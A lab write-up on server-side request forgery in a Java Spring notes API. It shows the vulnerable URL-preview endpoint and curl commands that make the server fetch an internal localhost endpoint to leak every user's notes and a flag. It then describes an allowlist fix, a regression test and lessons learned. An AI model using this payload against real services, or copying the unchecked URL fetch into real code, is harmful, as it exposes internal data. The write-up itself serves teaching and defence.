# Server-Side Request Forgery (SSRF)

**Category:** [API7:2023 Server Side Request Forgery](https://owasp.org/API-Security/editions/2023/en/0xa7-server-side-request-forgery/) (OWASP API Security Top 10), CWE-918.

**Impact:** Any logged-in user can read every note through an internal endpoint that is closed to the outside.

SSRF happens when a server makes a request to an address chosen by the user.
The attacker cannot reach the internal network, but the server can, so the
attacker asks the server to go there and bring back the answer.

## The vulnerable code

The API has an internal endpoint that returns all the notes. It asks for no
token, because it only answers requests that come from the same machine:

```java
@GetMapping("/notes")
public Iterable<Note> getInternalNotes(HttpServletRequest request) {
    if (request.getRemoteAddr().equals(request.getLocalAddr())) {
        return noteRepository.findAll();
    }
    throw new ResponseStatusException(HttpStatus.NOT_FOUND);
}
```

It also has a preview feature, like the one a chat app uses to show the page
behind a link. It downloads a URL and returns the content:

```java
@GetMapping("/preview")
public String previewUrl(@RequestParam("url") String url, @RequestHeader("Authorization") String authorization) {
    jwtService.readToken(authorization.substring(7));
    return RestClient.create().get().uri(url).retrieve().body(String.class);
}
```

The token is checked, but the URL is not. The user decides where the server
connects.

## The attack

From another address, the internal endpoint looks like it does not exist. On
Linux, `--interface` simulates that from the same computer:

```bash
curl -i --interface 127.0.0.2 http://127.0.0.1:8080/api/internal/notes
# HTTP/1.1 404
```

Alice logs in and asks the preview feature to fetch that endpoint for her:

```bash
TOKEN=$(curl -s -X POST http://localhost:8080/api/login \
  -H "Content-Type: application/json" \
  -d '{"name":"alice","password":"letmein"}')

curl -i -H "Authorization: Bearer $TOKEN" \
  "http://localhost:8080/api/notes/preview?url=http://localhost:8080/api/internal/notes"
```

The response is `200` with every note, including this one:

```
{"text":"FLAG{ssrf_th3_s3rv3r_4sks_f0r_m3}","owner":"bob","id":5}
```

The `localhost` inside `url` is the server itself. The internal endpoint sees a
request from its own machine and answers it.

![The preview endpoint returns all the notes from the internal endpoint, including Bob's flag](images/ssrf-attack.png)

## The fix

The server now has a list of the hosts it can visit, in `application.properties`:

```properties
preview.allowed-hosts=example.com,google.com
```

The code checks the host before it downloads anything:

```java
if (!allowedList.contains(URI.create(url).getHost())) {
    throw new ResponseStatusException(HttpStatus.BAD_REQUEST);
}
```

The check uses the host, not the whole text of the URL. Checking that the URL
ends in `.com` would accept `http://localhost:8080/api/internal/notes?x=.com`,
which still goes to `localhost`.

Redirects matter too, because an allowed site could send the server back to
`localhost`. I tested this case: the `RestClient` used here does not follow
redirects, so nothing leaks.

![An allowed site returns 200 and the attack now returns 400](images/ssrf-fixed.png)

## The test

```java
@Test
void previewIsNotVulnerableToSsrf() throws Exception {
    mockMvc.perform(get("/api/notes/preview")
                    .param("url", "http://localhost:8080/api/internal/notes")
                    .header("Authorization", bearer("alice")))
            .andExpect(status().isBadRequest());
}
```

The test repeats the attack and expects `400`. Without the check it fails,
because the server tries to connect to `localhost`. With the check it passes.

## What I learned

- **Blocking `localhost` is not enough.** The same machine is also `127.0.0.1`,
  `[::1]`, its network IP, or any domain that points to it. A list of forbidden
  addresses always misses one, so a list of allowed hosts is safer.
- **An allowlist does not fit every feature.** A chat app has to preview any
  site. In that case the server should resolve the domain, reject internal IP
  addresses, and connect to the same IP it checked. Running the downloads on a
  machine with no access to the internal network adds another barrier.
- **The origin of a request does not prove who asked for it.** The internal
  endpoint trusted its own machine, but the request was really Alice's. Asking
  for authentication there too would have stopped this attack.
